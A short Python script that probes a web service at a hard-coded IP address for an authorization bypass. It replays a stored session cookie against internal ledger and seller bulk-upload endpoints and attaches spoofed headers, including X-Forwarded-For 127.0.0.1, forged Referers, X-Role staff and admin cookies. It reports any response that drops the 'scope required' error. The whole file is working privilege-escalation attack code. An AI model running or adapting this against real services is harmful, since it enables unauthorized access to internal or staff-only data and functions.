import json, urllib.request, urllib.error, time
B="http://20.207.193.56:8800"
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36"
lsid=open('fuzz/lsid.txt').read().strip()
def call(path, hdrs):
    h={"User-Agent":UA,"Cookie":"lsid="+lsid}
    h.update(hdrs)
    data=json.dumps({"manifest":"{}","sig":"x"}).encode() if path.endswith('/bulk') else None
    if data: h["Content-Type"]="application/json"
    r=urllib.request.Request(B+path, data=data, headers=h, method="POST" if data else "GET")
    time.sleep(0.4)
    try:
        with urllib.request.urlopen(r, timeout=25) as resp: return resp.status, resp.read().decode()[:200]
    except urllib.error.HTTPError as e: return e.code, e.read().decode()[:200]
    except Exception as e: return -1, str(e)
cases=[
 ("xff local", {"X-Forwarded-For":"127.0.0.1"}),
 ("xff local+realip", {"X-Forwarded-For":"127.0.0.1","X-Real-IP":"127.0.0.1"}),
 ("forwarded", {"Forwarded":"for=127.0.0.1;host=localhost;proto=http"}),
 ("x-originating-ip", {"X-Originating-IP":"127.0.0.1"}),
 ("client-ip", {"Client-IP":"127.0.0.1"}),
 ("referer admin", {"Referer":"http://20.207.193.56:8800/admin"}),
 ("referer internal", {"Referer":"http://20.207.193.56:8800/internal"}),
 ("x-requested-with", {"X-Requested-With":"XMLHttpRequest"}),
 ("x-scope staff", {"X-Scope":"staff"}),
 ("x-caps staff", {"X-Caps":"staff"}),
 ("x-role staff", {"X-Role":"staff"}),
 ("x-user-scope", {"X-User-Scope":"staff"}),
 ("x-internal", {"X-Internal":"true"}),
 ("cookie role", {"Cookie":"lsid="+lsid+"; role=staff; scope=staff; caps=staff; admin=1; staff=1"}),
]
for path in ["/api/internal/ledger","/api/seller/bulk"]:
    for name,h in cases:
        st,b=call(path,h)
        ok = ("staff scope required" not in b) and ("seller scope required" not in b)
        if ok or st not in (200,401,403):
            print("CHANGE", path, name, st, b.replace('\n',' '))
    print("done", path)
